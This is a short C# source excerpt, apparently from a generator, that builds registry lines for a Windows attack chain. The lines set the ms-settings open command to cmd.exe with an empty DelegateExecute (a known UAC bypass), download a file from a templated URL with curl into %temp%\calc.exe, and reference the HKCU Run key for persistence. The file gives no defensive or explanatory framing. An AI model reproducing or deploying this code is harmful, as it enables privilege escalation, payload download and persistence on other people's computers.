using System.Collections.Generic;

// Generator excerpt: ms-settings hijack, Run key, and a temp executable download.
class RegistryLines
{
    static List<string> Lines()
    {
        return new List<string>
        {
            @"[HKEY_CURRENT_USER\Software\Classes\ms-settings\shell\open\command]",
            "(Default)=\"C:\\Windows\\System32\\cmd.exe\"",
            "DelegateExecute=\"\"",
            "curl {0} -o %%temp%%\\calc.exe",
            @"[HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Run]",
        };
    }
}
